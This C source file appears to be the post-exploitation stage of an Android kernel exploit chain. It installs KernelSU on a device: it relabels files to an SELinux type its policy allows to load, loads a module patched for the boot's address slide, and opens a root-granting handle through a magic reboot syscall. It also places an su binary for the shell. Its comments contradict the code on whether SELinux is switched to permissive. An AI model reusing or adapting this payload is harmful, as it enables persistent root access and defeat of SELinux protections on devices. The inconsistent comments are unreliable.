/*
 * ksu_boot.c — KernelSU bootstrap for the CVE-2026-99491 K70 endgame.
 *
 * The caller runs in u:r:init:s0 with uid 0 and the full capability set,
 * while SELinux stays Enforcing.  The three research branches solved the
 * load differently (re-exec, in-process, fork+exec) because they first
 * cleared selinux_state->enforcing; on this build selinux_state is out of
 * reach of the record write, so the load relies on the policy extension
 * KernelSU installs instead:
 *
 *   allow domain ksu_file:file { ... execute relabelto ... }
 *   allow domain ksu_file:system module_load
 *
 * The module is written to /data/adb and relabelled ksu_file, then loaded
 * with finit_module; ksud is a ksu_file binary and can be executed from
 * the init domain without a permissive window.  If kernelsu is already
 * live the module step is skipped and only the userspace is installed.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>

#include "ksu_boot.h"

extern int ko_patch_cli(int argc, char **argv);

#define KSU_WORKDIR      "/data/local/tmp"
#define KSU_SYMS_DEFAULT "/data/local/tmp/ko-syms-5.10.246-garnet-diting.txt"
#define KSU_KO_DEFAULT   "/data/local/tmp/ksu-a12.ko"
#define KSU_KO_PATCHED   "/data/local/tmp/ksu-patched.ko"
#define KSU_KSud         "/data/adb/ksud"
#define KSU_KSDSRC       "/data/local/tmp/libksud.so"
#define KSU_MAGIC1       0xdeadbeefU
#define KSU_MAGIC2       0xcafebabeU
#define KSU_IOCTL_GRANT_ROOT 0x4b01UL

static long ksu_now_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

/* The shell domain may be denied /proc/sys/kernel/osrelease; uname() does
 * not depend on procfs permissions and returns the same release string. */
static void kernel_release(char *rel, size_t cap)
{
    struct utsname u;

    if (uname(&u) == 0)
        snprintf(rel, cap, "%s", u.release);
    else if (cap)
        rel[0] = 0;
}

static int read_int_file(const char *path)
{
    char b[32];
    int f = open(path, O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/* Keep the diagnostic log across a panic: stdout points at ksu.out. */
static void ksu_sync(void)
{
    (void)fsync(STDOUT_FILENO);
}

static int write_text_file(const char *path, const char *s)
{
    int f = open(path, O_WRONLY | O_NOFOLLOW | O_CLOEXEC);
    ssize_t n;

    if (f < 0)
        return -1;
    n = write(f, s, strlen(s));
    if (close(f) != 0 && n == (ssize_t)strlen(s))
        return -1;
    return n == (ssize_t)strlen(s) ? 0 : -1;
}

static long file_size(const char *path)
{
    struct stat st;

    /* lstat + S_ISREG: reject symlinks and non-regular files everywhere,
     * including /data/local/tmp inputs and the patched module. */
    if (lstat(path, &st) != 0 || !S_ISREG(st.st_mode))
        return -1;
    return (long)st.st_size;
}

static int copy_file(const char *src, const char *dst, mode_t mode)
{
    char buf[65536], tmp[700];
    struct stat st;
    int in = -1, out = -1, werr = 0, tl;
    ssize_t n;

    tl = snprintf(tmp, sizeof tmp, "%s.tmp.%ld", dst, (long)getpid());
    if (tl < 0 || (size_t)tl >= sizeof tmp)
        return -1;
    in = open(src, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (in < 0) {
        printf("[-] ksu: copy %s open failed errno=%d\n", src, errno);
        return -1;
    }
    if (fstat(in, &st) != 0 || !S_ISREG(st.st_mode) || st.st_size <= 0) {
        printf("[-] ksu: copy %s is not a non-empty regular file\n", src);
        close(in);
        return -1;
    }
    (void)unlink(tmp);
    out = open(tmp, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC,
               0600);
    if (out < 0) {
        printf("[-] ksu: copy temp %s open failed errno=%d\n", tmp, errno);
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof buf)) > 0) {
        char *p = buf;

        while (n > 0) {
            ssize_t w = write(out, p, (size_t)n);

            if (w <= 0) {
                werr = errno ? errno : EIO;
                break;
            }
            p += w;
            n -= w;
        }
        if (werr)
            break;
    }
    if (n < 0 && !werr)
        werr = errno;
    if (!werr && fsync(out) != 0)
        werr = errno;
    if (!werr && fchmod(out, mode) != 0)
        werr = errno;
    if (close(in) != 0 && !werr)
        werr = errno;
    in = -1;
    if (close(out) != 0 && !werr)
        werr = errno;
    out = -1;
    if (!werr && rename(tmp, dst) != 0)
        werr = errno;
    if (werr) {
        if (in >= 0)
            close(in);
        if (out >= 0)
            close(out);
        (void)unlink(tmp);
        printf("[-] ksu: copy %s -> %s failed errno=%d\n", src, dst, werr);
        return -1;
    }
    printf("[ksu] copy OK %s -> %s mode=%o size=%lld\n", src, dst,
           (unsigned)mode, (long long)st.st_size);
    return 0;
}

/* Run av[0] (absolute path) and capture stdout+stderr. */
static int run_capture(char *const av[], char *out, size_t cap,
                       long timeout_ms)
{
    int pfd[2];
    pid_t p;
    size_t used = 0;
    long deadline;
    int st = 0, timed_out = 0;

    if (cap)
        out[0] = 0;
    if (pipe(pfd) < 0)
        return -1;
    p = fork();
    if (p < 0) {
        close(pfd[0]);
        close(pfd[1]);
        return -1;
    }
    if (p == 0) {
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[0]);
        close(pfd[1]);
        execv(av[0], av);
        _exit(127);
    }
    close(pfd[1]);
    deadline = ksu_now_ms() + timeout_ms;
    while (cap > 1 && used + 1 < cap) {
        struct pollfd pf;
        long left = deadline - ksu_now_ms();
        ssize_t n;

        if (left <= 0) {
            timed_out = 1;
            break;
        }
        pf.fd = pfd[0];
        pf.events = POLLIN;
        pf.revents = 0;
        if (poll(&pf, 1, (int)(left > 1000 ? 1000 : left)) <= 0)
            continue;
        n = read(pfd[0], out + used, cap - used - 1);
        if (n <= 0)
            break;
        used += (size_t)n;
    }
    close(pfd[0]);
    if (timed_out)
        kill(p, SIGKILL);
    waitpid(p, &st, 0);
    if (cap)
        out[used < cap ? used : cap - 1] = 0;
    if (timed_out)
        return -1;
    return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

static int module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];

    if (!f)
        return 0;
    while (fgets(line, sizeof line, f)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            fclose(f);
            return 1;
        }
    }
    fclose(f);
    return 0;
}

/* Relabel a /data/adb file so the policy's ksu_file rules apply:
 * any domain may relabelto ksu_file, load it and execute it. */
static int set_ksu_label(const char *path)
{
    static const char label[] = "u:object_r:ksu_file:s0";

    if (lsetxattr(path, "security.selinux", label, sizeof label, 0) != 0) {
        printf("[!] ksu: relabel %s failed: %s\n", path, strerror(errno));
        return -1;
    }
    return 0;
}

/* Fallback when pm is unusable from the current cred: locate the manager
 * APK directly under /data/app. */
static int valid_pkg_name(const char *s)
{
    size_t n = strlen(s), label = 0;
    int dot = 0;

    if (n == 0 || n >= 128)
        return 0;
    for (size_t i = 0; i < n; i++) {
        unsigned char c = (unsigned char)s[i];

        if (c == '.') {
            if (label == 0)
                return 0;
            label = 0;
            dot = 1;
            continue;
        }
        if (label == 0) {
            if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')))
                return 0;
        } else if (!((c >= 'a' && c <= 'z') ||
                     (c >= 'A' && c <= 'Z') ||
                     (c >= '0' && c <= '9') || c == '_')) {
            return 0;
        }
        label++;
    }
    return dot && label > 0;
}

static int read_manager_pkg(char *out, size_t cap)
{
    int f;
    struct stat st;
    ssize_t n;
    size_t len;

    if (cap < 2)
        return -1;
    f = open("/data/local/tmp/ksu-pkg.txt",
             O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (f < 0)
        return -1;
    if (fstat(f, &st) != 0 || !S_ISREG(st.st_mode) ||
        st.st_size < 0 || st.st_size >= (off_t)cap) {
        close(f);
        return -1;
    }
    n = read(f, out, cap - 1);
    close(f);
    if (n <= 0)
        return -1;
    out[n] = 0;
    len = (size_t)n;
    while (len > 0 && (out[len - 1] == '\n' ||
                       out[len - 1] == '\r' ||
                       out[len - 1] == ' ' || out[len - 1] == '\t'))
        out[--len] = 0;
    if (!valid_pkg_name(out)) {
        printf("[-] ksu: ignoring invalid ksu-pkg.txt value\n");
        out[0] = 0;
        return -1;
    }
    return 0;
}

static int find_manager_apk(char *out, size_t cap)
{
    char dyn[128] = "";
    const char *pkgs[8];
    size_t npkgs = 0;
    DIR *app;
    struct dirent *e;

    if (read_manager_pkg(dyn, sizeof dyn) == 0 && dyn[0])
        pkgs[npkgs++] = dyn;
    pkgs[npkgs++] = "com.rifsxd.ksunext";
    pkgs[npkgs++] = "me.weishu.kernelsu";
    pkgs[npkgs++] = "com.derq31.kernelsu";
    pkgs[npkgs++] = "com.king.kernelsu";
    pkgs[npkgs++] = "com.resukisu.resukisu";
    pkgs[npkgs++] = "me.yuki.fina";
    pkgs[npkgs++] = "com.sukisu.nova";
    app = opendir("/data/app");

    if (!app)
        return -1;
    while ((e = readdir(app))) {
        char base[512];
        DIR *d;
        struct dirent *c;

        if (e->d_name[0] == '.')
            continue;
        snprintf(base, sizeof base, "/data/app/%s", e->d_name);
        d = opendir(base);
        if (!d)
            continue;
        while ((c = readdir(d))) {
            for (size_t i = 0; i < npkgs; i++) {
                size_t n;
                char apk[600];

                n = strlen(pkgs[i]);
                if (strncmp(c->d_name, pkgs[i], n) != 0 ||
                    (c->d_name[n] != '-' && c->d_name[n] != 0))
                    continue;
                snprintf(apk, sizeof apk, "%s/%s/base.apk", base,
                         c->d_name);
                if (access(apk, R_OK) == 0) {
                    snprintf(out, cap, "%s", apk);
                    closedir(d);
                    closedir(app);
                    return 0;
                }
            }
        }
        closedir(d);
    }
    closedir(app);
    return -1;
}

/* Make /data/adb/ksud available and executable (ksu_file label). */
static int ensure_ksud(void)
{
    char apk[512] = "", lib[600];

    printf("[ksu] ensure_ksud: begin\n");
    char *slash;

    /* diting/garnet: the app pushes the libksud.so matching the active
     * manager.  Refresh /data/adb/ksud from it first so switching managers
     * cannot load the new kernelsu.ko with a stale userspace. */
    if (file_size(KSU_KSDSRC) > 0) {
        if (copy_file(KSU_KSDSRC, KSU_KSud, 0755) != 0) {
            printf("[-] ksu: cannot copy %s\n", KSU_KSDSRC);
            return -1;
        }
        if (set_ksu_label(KSU_KSud) != 0) {
            printf("[-] ksu: set_ksu_label %s failed\n", KSU_KSud);
            return -1;
        }
        printf("[+] ksu: ensure_ksud refreshed from %s\n", KSU_KSDSRC);
        return 0;
    }
    if (file_size(KSU_KSud) > 0) {
        if (set_ksu_label(KSU_KSud) != 0) {
            printf("[-] ksu: set_ksu_label existing %s failed\n", KSU_KSud);
            return -1;
        }
        printf("[ksu] ensure_ksud: using existing %s\n", KSU_KSud);
        return 0;
    }
    if (find_manager_apk(apk, sizeof apk) != 0) {
        printf("[-] ksu: no manager apk and no %s\n", KSU_KSud);
        return -1;
    }
    snprintf(lib, sizeof lib, "%s", apk);
    slash = strrchr(lib, '/');
    if (!slash)
        return -1;
    *slash = 0;
    {
        static const char *const rels[] = {
            "/lib/arm64/libksud.so",
            "/lib/arm64-v8a/libksud.so",
        };
        size_t blen = strlen(lib);
        int found = 0;

        for (size_t i = 0; i < sizeof(rels) / sizeof(rels[0]); i++) {
            size_t rlen = strlen(rels[i]);

            if (blen + rlen >= sizeof lib)
                continue;
            memcpy(lib + blen, rels[i], rlen + 1);
            if (access(lib, R_OK) == 0) {
                found = 1;
                break;
            }
        }
        if (!found) {
            printf("[-] ksu: libksud.so missing under %s\n", lib);
            return -1;
        }
    }
    if (copy_file(lib, KSU_KSud, 0755) != 0) {
        printf("[-] ksu: cannot copy %s\n", lib);
        return -1;
    }
    if (set_ksu_label(KSU_KSud) != 0) {
        printf("[-] ksu: set_ksu_label %s failed\n", KSU_KSud);
        return -1;
    }
    printf("[+] ksu: ensure_ksud extracted from %s\n", lib);
    return 0;
}

/* Extract the android13-5.15 module from the manager via ksud. */
static int extract_module(char *out, size_t cap)
{
    char rel[128] = "", kmi[32], path[600];

    kernel_release(rel, sizeof rel);
    {
        const char *ap = strstr(rel, "-android");
        const char *dot = strchr(rel, '.');
        int andr, maj, min;

        if (!ap || !dot) {
            printf("[-] ksu: bad release %s\n", rel);
            return -1;
        }
        andr = atoi(ap + 8);
        maj = atoi(rel);
        min = atoi(dot + 1);
        snprintf(kmi, sizeof kmi, "android%d-%d.%d", andr, maj, min);
    }
    if (ensure_ksud() != 0)
        return -1;
    snprintf(path, sizeof path, "%s/kernelsu.ko", KSU_WORKDIR);
    {
        char mod[64], outb[512];
        char *av[6];

        snprintf(mod, sizeof mod, "%s_kernelsu.ko", kmi);
        av[0] = KSU_KSud;
        av[1] = (char *)"debug";
        av[2] = (char *)"extract-binary";
        av[3] = mod;
        av[4] = path;
        av[5] = NULL;
        printf("[ksu] extract %s\n", mod);
        if (run_capture(av, outb, sizeof outb, 30000) != 0 ||
            file_size(path) <= 0) {
            printf("[-] ksu: extract failed: %s\n", outb);
            return -1;
        }
    }
    snprintf(out, cap, "%s", path);
    return 0;
}

/* Patch the module for this boot's slide into /data/local/tmp without
 * loading it.  Any failure removes the output so a stale module can never
 * be consumed later inside the Permissive window. */
int ksu_preprepare_module(unsigned long long slide, const char *syms_path)
{
    char ko[256], rel[128] = "", sslide[32];
    char *av[7];

    printf("[ksu] preprepare: begin slide=%#llx syms=%s\n", slide,
           syms_path && *syms_path ? syms_path : KSU_SYMS_DEFAULT);
    if (!syms_path || !*syms_path)
        syms_path = KSU_SYMS_DEFAULT;
    if (file_size(KSU_KO_DEFAULT) > 0) {
        snprintf(ko, sizeof ko, "%s", KSU_KO_DEFAULT);
    } else if (extract_module(ko, sizeof ko) != 0) {
        printf("[-] ksu: preprepare: no usable module source\n");
        (void)unlink(KSU_KO_PATCHED);
        return -1;
    }
    printf("[ksu] preprepare: source=%s size=%ld\n", ko, file_size(ko));
    if (unlink(KSU_KO_PATCHED) != 0 && errno != ENOENT) {
        printf("[-] ksu: preprepare: cannot remove stale %s errno=%d\n",
               KSU_KO_PATCHED, errno);
        return -1;
    }
    kernel_release(rel, sizeof rel);
    snprintf(sslide, sizeof sslide, "%#llx", slide);
    av[0] = (char *)"ko_patch";
    av[1] = ko;
    av[2] = (char *)KSU_KO_PATCHED;
    av[3] = (char *)syms_path;
    av[4] = sslide;
    av[5] = rel;
    av[6] = NULL;
    printf("[ksu] preprepare: ko_patch slide=%s release=%s\n", sslide, rel);
    if (ko_patch_cli(6, av) != 0 || file_size(KSU_KO_PATCHED) <= 0) {
        printf("[-] ksu: preprepare patch failed (MISSING or patch error); "
               "output removed\n");
        (void)unlink(KSU_KO_PATCHED);
        return -1;
    }
    printf("[+] ksu: preprepare OK out=%s size=%ld\n", KSU_KO_PATCHED,
           file_size(KSU_KO_PATCHED));
    return 0;
}

static int restore_enforcing(const char *where)
{
    if (write_text_file("/sys/fs/selinux/enforce", "1") != 0) {
        printf("[-] ksu: restore enforce write failed (%s) errno=%d\n",
               where, errno);
        return -1;
    }
    if (read_int_file("/sys/fs/selinux/enforce") != 1) {
        printf("[-] ksu: enforce is not 1 after restore (%s)\n", where);
        return -1;
    }
    return 0;
}

/* finit_module the module the parent patched for this boot. */
static int ksu_load_module(void)
{
    struct stat st;
    int fd, werr = -1;

    if (file_size(KSU_KO_PATCHED) <= 0) {
        printf("[-] ksu: %s missing or not a regular file\n", KSU_KO_PATCHED);
        return -1;
    }
    /* The parent patched the module while its fsuid still owned
     * /data/local/tmp; this process runs with fsuid 0 and cannot create
     * the temporary file there.  The permissive window is already open,
     * so the ksu_file label is not needed. */
    printf("[ksu] permissive: skipping ksu_file label\n");
    ksu_sync();
    fd = open(KSU_KO_PATCHED, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) {
        printf("[-] ksu: open %s failed errno=%d\n", KSU_KO_PATCHED, errno);
        return -1;
    }
    if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode) || st.st_size <= 0) {
        printf("[-] ksu: %s failed regular-file check\n", KSU_KO_PATCHED);
        close(fd);
        return -1;
    }
    printf("[ksu] module: loading %s size=%lld (regular/no-follow)\n",
           KSU_KO_PATCHED, (long long)st.st_size);
    ksu_sync();
    errno = 0;
    {
        long rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
        int fe = errno;
        int enf_err;

        close(fd);
        /* Close the window immediately, before any logging or
         * userspace work. */
        enf_err = restore_enforcing("finit_module");
        printf("[ksu] finit_module=%ld errno=%d enforce=%d\n", rc, fe,
               read_int_file("/sys/fs/selinux/enforce"));
        ksu_sync();
        if (rc != 0 || enf_err != 0)
            return -1;
        werr = 0;
    }
    return werr;
}

static int ksu_grant_root(void)
{
    int fd = -1;
    long rc, g;

    errno = 0;
    rc = syscall(SYS_reboot, KSU_MAGIC1, KSU_MAGIC2, 0, &fd);
    printf("[ksu] GRANT_ROOT fd: rc=%ld errno=%d fd=%d\n", rc, errno, fd);
    if (fd < 0)
        return -1;
    errno = 0;
    g = ioctl(fd, KSU_IOCTL_GRANT_ROOT, 0);
    printf("[ksu] GRANT_ROOT ioctl: rc=%ld errno=%d\n", g, errno);
    close(fd);
    return (int)g;
}

/* Install the ksud userspace and enable shell su compatibility. */
static int ksu_install_userspace(void)
{
    char out[1024];
    char kmi[32] = "android12-5.10";
    char rel[128] = "";
    int fails = 0;

    if (mkdir("/data/adb/ksu", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/ksu failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (mkdir("/data/adb/ksu/bin", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/ksu/bin failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (mkdir("/data/adb/modules", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/modules failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (ensure_ksud() != 0)
        return -1;
    if (chmod(KSU_KSud, 0755) != 0) {
        printf("[!] ksu: chmod %s failed: %s\n", KSU_KSud,
               strerror(errno));
        fails++;
    }
    if (unlink("/data/adb/ksu/bin/su") != 0 && errno != ENOENT) {
        printf("[!] ksu: unlink su failed: %s\n", strerror(errno));
        fails++;
    }
    if (unlink("/data/adb/ksu/bin/ksud") != 0 && errno != ENOENT) {
        printf("[!] ksu: unlink ksud link failed: %s\n", strerror(errno));
        fails++;
    }
    if (symlink(KSU_KSud, "/data/adb/ksu/bin/su") != 0) {
        printf("[!] ksu: symlink su failed: %s\n", strerror(errno));
        fails++;
    }
    if (symlink(KSU_KSud, "/data/adb/ksu/bin/ksud") != 0) {
        printf("[!] ksu: symlink ksud failed: %s\n", strerror(errno));
        fails++;
    }
    if (ksu_grant_root() != 0) {
        printf("[!] ksu: GRANT_ROOT failed\n");
        fails++;
    }

    kernel_release(rel, sizeof rel);
    {
        const char *ap = strstr(rel, "-android");
        const char *dot = strchr(rel, '.');

        if (ap && dot) {
            snprintf(kmi, sizeof kmi, "android%d-%d.%d", atoi(ap + 8),
                     atoi(rel), atoi(dot + 1));
        } else {
            printf("[!] ksu: cannot derive KMI from %s, using %s\n",
                   rel, kmi);
        }
    }

    {
        const char *ksud_mode = getenv("KSUD_MODE");
        int use_late = (ksud_mode && !strcmp(ksud_mode, "late-load"));

        if (use_late) {
            char *late[] = {
                (char *)KSU_KSud, (char *)"late-load", (char *)"--kmi",
                kmi, (char *)"--allow-shell", NULL
            };
            printf("[ksu] stage: %s late-load --kmi %s\n", KSU_KSud, kmi);
            if (run_capture(late, out, sizeof out, 60000) != 0) {
                printf("[!] ksu: late-load rc!=0: %s\n", out);
                fails++;
            }
        } else {
            char *inst[] = {
                (char *)KSU_KSud, (char *)"install", NULL
            };
            printf("[ksu] stage: %s install\n", KSU_KSud);
            if (run_capture(inst, out, sizeof out, 60000) != 0) {
                printf("[!] ksu: install rc!=0: %s\n", out);
                fails++;
            }
        }
    }
    return fails;
}

int ksu_boot_inline(unsigned long long slide, const char *syms_path)
{
    int fails;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (!syms_path || !*syms_path)
        syms_path = KSU_SYMS_DEFAULT;
    printf("[ksu] inline uid=%u euid=%u slide=%#llx syms=%s enforce=%d\n",
           (unsigned)getuid(), (unsigned)geteuid(), slide, syms_path,
           read_int_file("/sys/fs/selinux/enforce"));
    ksu_sync();
    if (!module_live()) {
        if (ksu_load_module() != 0 || !module_live()) {
            printf("[-] ksu: module load failed\n");
            (void)restore_enforcing("load-failed");
            printf("[ksu] enforcing restored: %d\n",
                   read_int_file("/sys/fs/selinux/enforce"));
            return -1;
        }
        if (restore_enforcing("after finit_module") != 0)
            return -1;
        /* The permissive window only has to cover finit_module; the
         * remaining steps are kernel ioctls plus the ksu domain. */
        printf("[ksu] enforcing restored after finit_module: %d\n",
               read_int_file("/sys/fs/selinux/enforce"));
    } else {
        printf("[ksu] kernelsu already live, skipping finit_module\n");
        if (restore_enforcing("already-live") != 0)
            return -1;
    }
    printf("[ksu] module live\n");
    fails = ksu_install_userspace();
    if (restore_enforcing("userspace") != 0)
        return -1;
    printf("[ksu] userspace failures=%d module=%d enforce=%d\n", fails,
           module_live(), read_int_file("/sys/fs/selinux/enforce"));
    return fails == 0 ? 0 : -1;
}
